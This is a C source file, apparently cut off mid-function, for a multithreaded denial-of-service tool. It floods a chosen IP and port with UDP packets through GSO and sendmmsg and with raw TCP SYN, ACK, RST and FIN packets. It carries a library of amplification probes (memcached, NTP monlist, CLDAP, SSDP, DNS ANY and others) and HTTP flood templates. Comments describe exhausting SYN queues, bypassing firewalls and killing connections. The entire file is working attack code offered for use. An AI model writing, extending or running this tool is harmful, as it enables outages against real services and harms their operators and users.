#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/in.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/uio.h>
#include <signal.h>

/* ==================== TUNABLE CONSTANTS ==================== */
#define MAX_PACKET_SIZE     1472
#define MAX_THREADS         1024
#define MAX_BURST           8192
#define MAX_PAYLOADS        10000
#define SOCKETS_PER_THREAD  16
#define TIME_CHECK_INTERVAL 1024
#define SNDBUF_SIZE         (128 * 1024 * 1024)   /* 128MB send buffer */
#define GSO_SEGMENT_SIZE    1472
#define GSO_BATCH_SIZE      65507                  /* max UDP payload */
#define UDP_SEGMENT          103                   /* if not defined */


/* Attack modes */
#define MODE_UDP   0
#define MODE_TCP   1
#define MODE_BOTH  2

typedef struct {
    char ip_target[64];
    int port;
    int duration;
    int packet_size;
    int threads;
    int burst_size;
    int num_processes;
    int use_gso;        /* UDP Generic Segmentation Offload */
    int attack_mode;    /* MODE_UDP, MODE_TCP, MODE_BOTH */
} config_t;

typedef struct {
    config_t *cfg;
    int thread_id;
    int process_id;
    int use_tcp;        /* 0=UDP thread, 1=TCP thread */
} thread_arg_t;

/* ==================== PAYLOAD STORAGE ==================== */
static char payloads[MAX_PAYLOADS][MAX_PACKET_SIZE];
static int payload_lens[MAX_PAYLOADS];
static int total_payloads = 0;

/* Pre-shuffled index table per-thread to eliminate RNG from hot loop */
static __thread int shuffle_table[MAX_PAYLOADS];
static __thread int shuffle_pos = 0;

/* ==================== FAST PRNG (xorshift128+) ==================== */
static __thread uint64_t s0, s1;

static inline void seed_rng(int id) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    s0 = (uint64_t)ts.tv_nsec ^ ((uint64_t)id << 32) ^ (uint64_t)getpid() ^ 0xBEEFCAFE12345678ULL;
    s1 = s0 * 6364136223846793005ULL + 1442695040888963407ULL;
    if (s0 == 0) s0 = 0xdeadbeefcafe1234ULL;
    if (s1 == 0) s1 = 0x1234567890abcdefULL;
}

static inline uint64_t fast_rand(void) {
    uint64_t x = s0;
    uint64_t y = s1;
    s0 = y;
    x ^= x << 23;
    s1 = x ^ y ^ (x >> 17) ^ (y >> 26);
    return s1 + y;
}

/* Fisher-Yates shuffle for pre-shuffled payload indices */
static void build_shuffle_table(void) {
    for (int i = 0; i < total_payloads; i++)
        shuffle_table[i] = i;
    for (int i = total_payloads - 1; i > 0; i--) {
        int j = fast_rand() % (i + 1);
        int tmp = shuffle_table[i];
        shuffle_table[i] = shuffle_table[j];
        shuffle_table[j] = tmp;
    }
    shuffle_pos = 0;
}

static inline int next_payload_idx(void) {
    if (shuffle_pos >= total_payloads) {
        /* Re-shuffle when exhausted */
        build_shuffle_table();
    }
    return shuffle_table[shuffle_pos++];
}

/* ==================== PAYLOAD GENERATION ==================== */
static void add_payload(const unsigned char *data, int len) {
    if (total_payloads >= MAX_PAYLOADS || len > MAX_PACKET_SIZE || len <= 0) return;
    memcpy(payloads[total_payloads], data, len);
    payload_lens[total_payloads] = len;
    total_payloads++;
}

static void generate_payloads(void) {
    /* --- Minecraft Server List Ping --- */
    const unsigned char mc_ping[] = "\xFE\x01";
    add_payload(mc_ping, sizeof(mc_ping) - 1);

    /* --- Valve Source Engine Query --- */
    const unsigned char valve_ping[] = "\xFF\xFF\xFF\xFFTSource Engine Query";
    add_payload(valve_ping, sizeof(valve_ping) - 1);

    /* --- NTP Monlist (amplification ~557x) --- */
    const unsigned char ntp_amp[] = "\x17\x00\x03\x2a\x00\x00\x00\x00";
    add_payload(ntp_amp, sizeof(ntp_amp));

    /* --- DNS Standard Query --- */
    const unsigned char dns_flood[] = "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06google\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_flood, sizeof(dns_flood) - 1);

    /* --- CLDAP (amplification ~56x) --- */
    const unsigned char cldap[] = "\x30\x84\x00\x00\x00\x29\x02\x01\x01\x63\x84\x00\x00\x00\x22\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x84\x00\x00\x00\x0c\x30\x84\x00\x00\x00\x08\x04\x00\x04\x00\x04\x00\x04\x00";
    add_payload(cldap, sizeof(cldap) - 1);

    /* --- SSDP (amplification ~30x) --- */
    const unsigned char ssdp[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:ssdp:all\r\nMX:2\r\n\r\n";
    add_payload(ssdp, sizeof(ssdp) - 1);

    /* --- HTTP Probe --- */
    const unsigned char http_probe[] = "GET /cdn-cgi/trace HTTP/1.1\r\nHost: example.com\r\n\r\n";
    add_payload(http_probe, sizeof(http_probe) - 1);

    /* --- DNS ANY Query (amplification ~28x) --- */
    const unsigned char dns_any[] = "\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06govdot\x03com\x00\x00\xFF\x00\x01";
    add_payload(dns_any, sizeof(dns_any) - 1);

    /* --- mDNS (amplification ~5x) --- */
    const unsigned char mDNS[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0C\x00\x01";
    add_payload(mDNS, sizeof(mDNS) - 1);

    /* --- Quake3 getstatus --- */
    const unsigned char q3status[] = "\xFF\xFF\xFF\xFFgetstatus";
    add_payload(q3status, sizeof(q3status) - 1);

    /* --- Memcached (amplification ~51000x) --- */
    const unsigned char memcached_payload[] = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n";
    add_payload(memcached_payload, sizeof(memcached_payload) - 1);

    /* --- CharGEN --- */
    const unsigned char chargen[] = "\x00";
    add_payload(chargen, sizeof(chargen));

    /* --- SNMP v2c public (amplification ~6x) --- */
    const unsigned char snmp[] = "\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04\x71\xb6\xe1\x0d\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00";
    add_payload(snmp, sizeof(snmp) - 1);

    /* --- WS-Discovery (amplification ~150x) --- */
    const unsigned char wsd[] =
        "<?xml version=\"1.0\" encoding=\"utf-8\" ?>"
        "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\" "
        "xmlns:wsa=\"http://schemas.xmlsoap.org/ws/2004/08/addressing\" "
        "xmlns:wsd=\"http://schemas.xmlsoap.org/ws/2005/04/discovery\">"
        "<soap:Header>"
        "<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>"
        "<wsa:MessageID>urn:uuid:12345678-abcd-efff-1234-abcdefabcdef</wsa:MessageID>"
        "<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>"
        "</soap:Header>"
        "<soap:Body><wsd:Probe/></soap:Body>"
        "</soap:Envelope>";
    add_payload((unsigned char *)wsd, strlen((char *)wsd));

    /* --- CoAP Discovery (amplification ~30x) --- */
    const unsigned char coap[] = "\x40\x01\x00\x01\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65";
    add_payload(coap, sizeof(coap) - 1);

    /* --- STUN Binding Request --- */
    const unsigned char stun[] = "\x00\x01\x00\x00\x21\x12\xa4\x42\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(stun, sizeof(stun));

    /* --- OpenVPN P_CONTROL_HARD_RESET_CLIENT_V2 --- */
    const unsigned char openvpn[] = "\x38\x01\x00\x00\x00\x00\x00\x00\x00";
    add_payload(openvpn, sizeof(openvpn) - 1);

    /* --- ARD Apple Remote Desktop (amplification ~35x) --- */
    const unsigned char ard[] = "\x00\x14\x00\x01\x03";
    add_payload(ard, sizeof(ard) - 1);

    /* --- Portmap/RPC (amplification ~7x) --- */
    const unsigned char portmap[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x02\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(portmap, sizeof(portmap) - 1);

    /* --- QUIC Initial (Version Negotiation trigger) --- */
    unsigned char quic_init[1200];
    memset(quic_init, 0, sizeof(quic_init));
    quic_init[0] = 0xc0; /* Long header, Initial */
    quic_init[1] = 0x00; quic_init[2] = 0x00; quic_init[3] = 0x00; quic_init[4] = 0x01;
    quic_init[5] = 0x08; /* DCID len */
    /* QUIC Initial must be >=1200 bytes — forces server to process */
    add_payload(quic_init, 1200);

    /* --- Citrix (amplification ~36x) --- */
    const unsigned char citrix[] = "\x1e\x00\x01\x30\x02\xfd\xa8\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix, sizeof(citrix) - 1);

    /* --- RDP over UDP (MS-RDPEUDP) --- */
    const unsigned char rdp_udp[] = "\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(rdp_udp, sizeof(rdp_udp) - 1);

    /* --- Teamspeak 3 serverinfo --- */
    const unsigned char ts3[] = "\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02";
    add_payload(ts3, sizeof(ts3) - 1);

    /* --- DVR/CCTV Discovery --- */
    const unsigned char dvr[] = "\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dvr, sizeof(dvr) - 1);

    /* --- Sentinel License Manager (amplification ~6x) --- */
    const unsigned char sentinel[] = "\x7a\x00\x00\x00\x00\x00";
    add_payload(sentinel, sizeof(sentinel) - 1);

    /* --- TFTP Read Request --- */
    const unsigned char tftp[] = "\x00\x01\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x00\x6f\x63\x74\x65\x74\x00";
    add_payload(tftp, sizeof(tftp) - 1);

    /* --- Ubiquiti Discovery --- */
    const unsigned char ubnt[] = "\x01\x00\x00\x00";
    add_payload(ubnt, sizeof(ubnt) - 1);

    /* --- DHCPDiscover --- */
    unsigned char dhcp[300];
    memset(dhcp, 0, sizeof(dhcp));
    dhcp[0] = 0x01; dhcp[1] = 0x01; dhcp[2] = 0x06; dhcp[3] = 0x00;
    dhcp[236] = 0x63; dhcp[237] = 0x82; dhcp[238] = 0x53; dhcp[239] = 0x63; /* magic cookie */
    dhcp[240] = 0x35; dhcp[241] = 0x01; dhcp[242] = 0x01; /* DHCP Discover */
    dhcp[243] = 0xff;
    add_payload(dhcp, 244);

    /* --- Wireguard Initiation (Type 1) --- */
    unsigned char wg[148];
    memset(wg, 0, sizeof(wg));
    wg[0] = 0x01; /* Type: Initiation */
    wg[1] = 0x00; wg[2] = 0x00; wg[3] = 0x00;
    add_payload(wg, sizeof(wg));

    /* --- SIP OPTIONS flood --- */
    const char sip[] = "OPTIONS sip:test@target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:test@1.1.1.1>;tag=abcd\r\n"
        "To: <sip:test@target>\r\n"
        "Call-ID: abcdef@1.1.1.1\r\n"
        "CSeq: 1 OPTIONS\r\n"
        "Max-Forwards: 70\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((unsigned char *)sip, strlen(sip));

    /* --- IPMI RMCP GetChannelAuth --- */
    const unsigned char ipmi[] = "\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5";
    add_payload(ipmi, sizeof(ipmi) - 1);

    /* ===================== Max-size random junk payloads ===================== */
    srand(time(NULL) ^ getpid());
    int remaining = MAX_PAYLOADS - total_payloads;
    for (int i = 0; i < remaining; i++) {
        /* Bias towards larger packets for more bandwidth consumption */
        int len;
        int r = rand() % 100;
        if (r < 50)      len = MAX_PACKET_SIZE;             /* 50% max size */
        else if (r < 80)  len = 1000 + (rand() % 472);      /* 30% large */
        else               len = 200 + (rand() % 800);       /* 20% medium */
        for (int j = 0; j < len; j++) {
            payloads[total_payloads][j] = rand() % 256;
        }
        payload_lens[total_payloads] = len;
        total_payloads++;
    }
}

/* ==================== TCP PAYLOAD TEMPLATES ==================== */
static const char *tcp_http_payloads[] = {
    /* HTTP GET flood variants */
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n\r\n",
    "GET /index.html HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\r\nAccept: text/html,application/xhtml+xml\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\n\r\n",
    "GET /api/v1/status HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/7.88.1\r\nAccept: application/json\r\nConnection: keep-alive\r\n\r\n",
    "GET /?q=%%08x%%08x%%08x HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0)\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
    /* HTTP POST flood */
    "POST /api/data HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 1024\r\nConnection: keep-alive\r\n\r\n",
    /* HTTP HEAD */
    "HEAD / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
};
#define NUM_HTTP_PAYLOADS (sizeof(tcp_http_payloads) / sizeof(tcp_http_payloads[0]))

/* Pre-built TCP payloads */
static char tcp_payloads[16][2048];
static int tcp_payload_lens[16];
static int tcp_total_payloads = 0;

static void generate_tcp_payloads(const char *target_ip) {
    tcp_total_payloads = 0;

    /* Build HTTP payloads with target IP */
    for (int i = 0; i < (int)NUM_HTTP_PAYLOADS && tcp_total_payloads < 16; i++) {
        tcp_payload_lens[tcp_total_payloads] = snprintf(
            tcp_payloads[tcp_total_payloads], sizeof(tcp_payloads[0]),
            tcp_http_payloads[i], target_ip
        );
        tcp_total_payloads++;
    }

    /* Add random binary payloads for raw TCP data flood */
    srand(time(NULL) ^ getpid() ^ 0xDEAD);
    while (tcp_total_payloads < 16) {
        int len = 512 + (rand() % 1024);
        for (int j = 0; j < len; j++)
            tcp_payloads[tcp_total_payloads][j] = rand() % 256;
        tcp_payload_lens[tcp_total_payloads] = len;
        tcp_total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== MAKE SOCKET NONBLOCKING ==================== */
static inline void set_nonblocking(int fd) {
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags >= 0) fcntl(fd, F_SETFL, flags | O_NONBLOCK);
}

/* ==================== GSO FLOOD (UDP_SEGMENT) ==================== */
static void flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = socket(AF_INET, SOCK_DGRAM, 0);
        if (socks[s] < 0) { socks[s] = socks[0]; continue; }

        int reuse = 1;
        setsockopt(socks[s], SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
        setsockopt(socks[s], SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));
        int sndbuf = SNDBUF_SIZE;
        setsockopt(socks[s], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

        struct sockaddr_in target;
        target.sin_family = AF_INET;
        target.sin_port = htons(cfg->port);
        inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);
        connect(socks[s], (struct sockaddr *)&target, sizeof(target));
    }

    /* Build GSO buffer — fill with payload data */
    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    char *gso_buffer = (char *)malloc(total_size);
    if (!gso_buffer) return;

    /* Fill buffer with repeating payload data */
    int offset = 0;
    while (offset < total_size) {
        int idx = next_payload_idx();
        int len = payload_lens[idx];
        if (len > seg_size) len = seg_size;
        if (offset + len > total_size) len = total_size - offset;
        memcpy(gso_buffer + offset, payloads[idx], len);
        /* Pad to segment boundary */
        int padded = seg_size;
        if (offset + padded > total_size) padded = total_size - offset;
        if (padded > len) memset(gso_buffer + offset + len, 0, padded - len);
        offset += padded;
    }

    /* Setup cmsg for UDP_SEGMENT */
    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct iovec iov;
    iov.iov_base = gso_buffer;
    iov.iov_len = total_size;

    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;

            /* Periodically refresh GSO buffer with new payload data */
            offset = 0;
            while (offset < total_size) {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > seg_size) len = seg_size;
                if (offset + len > total_size) len = total_size - offset;
                memcpy(gso_buffer + offset, payloads[idx], len);
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }
        }

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        sendmsg(cur_sock, &msg, MSG_DONTWAIT);
    }

    free(gso_buffer);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD (FALLBACK) ==================== */
static void flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = socket(AF_INET, SOCK_DGRAM, 0);
        if (socks[s] < 0) { socks[s] = socks[0]; continue; }

        int reuse = 1;
        setsockopt(socks[s], SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
        setsockopt(socks[s], SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));
        int sndbuf = SNDBUF_SIZE;
        setsockopt(socks[s], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

        struct sockaddr_in target;
        target.sin_family = AF_INET;
        target.sin_port = htons(cfg->port);
        inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);
        connect(socks[s], (struct sockaddr *)&target, sizeof(target));
    }

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;

    struct iovec iov[MAX_BURST];
    struct mmsghdr msgs[MAX_BURST];

    /* Pre-build structures — zero-copy pointer swap */
    memset(msgs, 0, sizeof(struct mmsghdr) * burst);
    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        /* Swap payload pointers — no memcpy */
        for (int i = 0; i < burst; i++) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > cfg->packet_size) len = cfg->packet_size;
            iov[i].iov_base = payloads[idx];
            iov[i].iov_len = len;
        }

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        sendmmsg(cur_sock, msgs, burst, MSG_DONTWAIT);
    }

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== TCP FLOOD ENGINE v3 — RAW SOCKET ==================== */
/*
 * RAW SOCKET TCP Flood — Maximum Power, No IP Spoofing:
 *
 * Uses SOCK_RAW + IP_HDRINCL to bypass kernel TCP stack completely.
 * Crafts IP+TCP headers manually using REAL source IP.
 * sendmmsg() batches hundreds of packets per syscall — same speed as UDP.
 *
 * Attack vectors (per batch, randomized):
 *   - SYN flood:     Exhaust server SYN queue / connection table
 *   - SYN+ACK flood: Confuse firewalls + conntrack
 *   - ACK flood:     Bypass stateful firewall rules
 *   - PSH+ACK flood: Force server to process data
 *   - RST flood:     Kill existing connections
 *   - FIN flood:     Trigger FIN_WAIT states
 *
 * No 3-way handshake overhead. Pure packet-level sending.
 * Requires root but does NOT require IP spoofing capability.
 */

#define TCP_RAW_BATCH       512   /* packets per sendmmsg() call */
#define TCP_RAW_SOCKETS     8     /* raw sockets per thread */

/* TCP flag combinations for attack rotation */
static const uint8_t tcp_flag_combos[] = {
    0x02,       /* SYN */
    0x02,       /* SYN (weighted more) */
    0x02,       /* SYN (weighted more) */
    0x12,       /* SYN+ACK */
    0x10,       /* ACK */
    0x18,       /* PSH+ACK */
    0x04,       /* RST */
    0x01,       /* FIN */
    0x11,       /* FIN+ACK */
    0x14,       /* RST+ACK */
};
#define NUM_TCP_FLAGS (sizeof(tcp_flag_combos) / sizeof(tcp_flag_combos[0]))

/* Pseudo header for TCP checksum computation */
struct pseudo_header {
    uint32_t src_addr;
    uint32_t dst_addr;
    uint8_t  placeholder;
    uint8_t  protocol;
    uint16_t tcp_length;
};

/* Fast internet checksum */
static inline uint16_t checksum(const void *data, int len) {
    const uint16_t *buf = (const uint16_t *)data;
    uint32_t sum = 0;
    while (len > 1) {
        sum += *buf++;
        len -= 2;
    }
    if (len == 1)
        sum += *(const uint8_t *)buf;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (uint16_t)(~sum);
}

/* Get local IP address by connecting a UDP socket to target */
static uint32_t get_local_ip(const char *target_ip) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return INADDR_ANY;

    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(80);
    inet_pton(AF_INET, target_ip, &target.sin_addr);

    connect(sock, (struct sockaddr *)&target, sizeof(target));

    struct sockaddr_in local;
    socklen_t len = sizeof(local);
    getsockname(sock, (struct sockaddr *)&local, &len);
    close(sock);

    return local.sin_addr.s_addr;
}

static void flood_tcp(config_t *cfg, int thread_id) {
    /* Get our real source IP */
    uint32_t src_ip = get_local_ip(cfg->ip_target);

    struct sockaddr_in dst_addr;
    dst_addr.sin_family = AF_INET;
    dst_addr.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &dst_addr.sin_addr);
    uint32_t dst_ip = dst_addr.sin_addr.s_addr;

    /* Create raw sockets */
    int raw_socks[TCP_RAW_SOCKETS];
    for (int s = 0; s < TCP_RAW_SOCKETS; s++) {
        raw_socks[s] = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
        if (raw_socks[s] < 0) {
            raw_socks[s] = raw_socks[0]; /* fallback */
            continue;
        }

        /* Tell kernel we build our own IP header */
        int one = 1;
        setsockopt(raw_socks[s], IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));

        /* Large send buffer */
        int sndbuf = SNDBUF_SIZE;
        setsockopt(raw_socks[s], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    }

    /* Pre-allocate packet buffers: IP header (20) + TCP header (20) + optional data */
    int pkt_data_len = 0; /* extra data after TCP header */
    int tcp_pkt_size = sizeof(struct iphdr) + sizeof(struct tcphdr) + pkt_data_len;

    /* Allocate batch of packets */
    char (*packets)[128] = malloc(TCP_RAW_BATCH * 128);
    if (!packets) return;

    /* Pre-allocate sendmmsg structures */
    struct mmsghdr *msgs = (struct mmsghdr *)calloc(TCP_RAW_BATCH, sizeof(struct mmsghdr));
    struct iovec *iovs = (struct iovec *)calloc(TCP_RAW_BATCH, sizeof(struct iovec));
    struct sockaddr_in *addrs = (struct sockaddr_in *)calloc(TCP_RAW_BATCH, sizeof(struct sockaddr_in));
    if (!msgs || !iovs || !addrs) return;

    /* Setup sendmmsg targets */
    for (int i = 0; i < TCP_RAW_BATCH; i++) {
        addrs[i] = dst_addr;
        iovs[i].iov_base = packets[i];
        iovs[i].iov_len = tcp_pkt_size;
        msgs[i].msg_hdr.msg_name = &addrs[i];
        msgs[i].msg_hdr.msg_namelen = sizeof(struct sockaddr_in);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    /* Pseudo header buffer for checksum (reused) */
    char csum_buf[sizeof(struct pseudo_header) + sizeof(struct tcphdr) + 64];

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;
    int flag_idx = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        /* Rotate TCP flags each batch for pattern diversity */
        uint8_t tcp_flags = tcp_flag_combos[flag_idx % NUM_TCP_FLAGS];
        flag_idx++;

        /* Decide if this batch includes payload data (PSH+ACK gets data) */
        pkt_data_len = (tcp_flags & 0x08) ? 64 : 0; /* PSH flag = add data */
        tcp_pkt_size = sizeof(struct iphdr) + sizeof(struct tcphdr) + pkt_data_len;

        /* Build batch of TCP packets with randomized fields */
        for (int i = 0; i < TCP_RAW_BATCH; i++) {
            char *pkt = packets[i];
            struct iphdr *ip = (struct iphdr *)pkt;
            struct tcphdr *tcp = (struct tcphdr *)(pkt + sizeof(struct iphdr));

            /* IP Header */
            ip->ihl = 5;
            ip->version = 4;
            ip->tos = 0;
            ip->tot_len = htons(tcp_pkt_size);
            ip->id = htons((uint16_t)(fast_rand() & 0xFFFF));
            ip->frag_off = 0;
            ip->ttl = 64 + (fast_rand() & 0x3F);  /* TTL 64-127 */
            ip->protocol = IPPROTO_TCP;
            ip->check = 0;
            ip->saddr = src_ip;  /* Our REAL IP — no spoofing */
            ip->daddr = dst_ip;

            /* IP checksum */
            ip->check = checksum(ip, sizeof(struct iphdr));

            /* TCP Header */
            memset(tcp, 0, sizeof(struct tcphdr));
            tcp->source = htons(1024 + (fast_rand() % 64511));  /* Random src port */
            tcp->dest = htons(cfg->port);
            tcp->seq = htonl((uint32_t)fast_rand());
            tcp->ack_seq = htonl((uint32_t)fast_rand());
            tcp->doff = 5;  /* 20 bytes TCP header, no options */

            /* Set TCP flags */
            tcp->syn = (tcp_flags & 0x02) ? 1 : 0;
            tcp->ack = (tcp_flags & 0x10) ? 1 : 0;
            tcp->psh = (tcp_flags & 0x08) ? 1 : 0;
            tcp->rst = (tcp_flags & 0x04) ? 1 : 0;
            tcp->fin = (tcp_flags & 0x01) ? 1 : 0;

            tcp->window = htons(65535);
            tcp->check = 0;
            tcp->urg_ptr = 0;

            /* Fill payload data if PSH */
            if (pkt_data_len > 0) {
                char *payload = pkt + sizeof(struct iphdr) + sizeof(struct tcphdr);
                for (int j = 0; j < pkt_data_len; j += 8)
                    *(uint64_t *)(payload + j) = fast_rand();
            }

            /* TCP checksum using pseudo header */
            struct pseudo_header *psh = (struct pseudo_header *)csum_buf;
            psh->src_addr = src_ip;
            psh->dst_addr = dst_ip;
            psh->placeholder = 0;
            psh->protocol = IPPROTO_TCP;
            psh->tcp_length = htons(sizeof(struct tcphdr) + pkt_data_len);

            memcpy(csum_buf + sizeof(struct pseudo_header), tcp,
                   sizeof(struct tcphdr) + pkt_data_len);

            tcp->check = checksum(csum_buf,
                                  sizeof(struct pseudo_header) + sizeof(struct tcphdr) + pkt_data_len);

            /* Update iov length for this packet */
            iovs[i].iov_len = tcp_pkt_size;
        }

        /* Fire the batch — sendmmsg sends all 512 packets in ONE syscall */
        int cur_sock = raw_socks[sock_idx % TCP_RAW_SOCKETS];
        sock_idx++;
        sendmmsg(cur_sock, msgs, TCP_RAW_BATCH, MSG_DONTWAIT);
    }

    /* Cleanup */
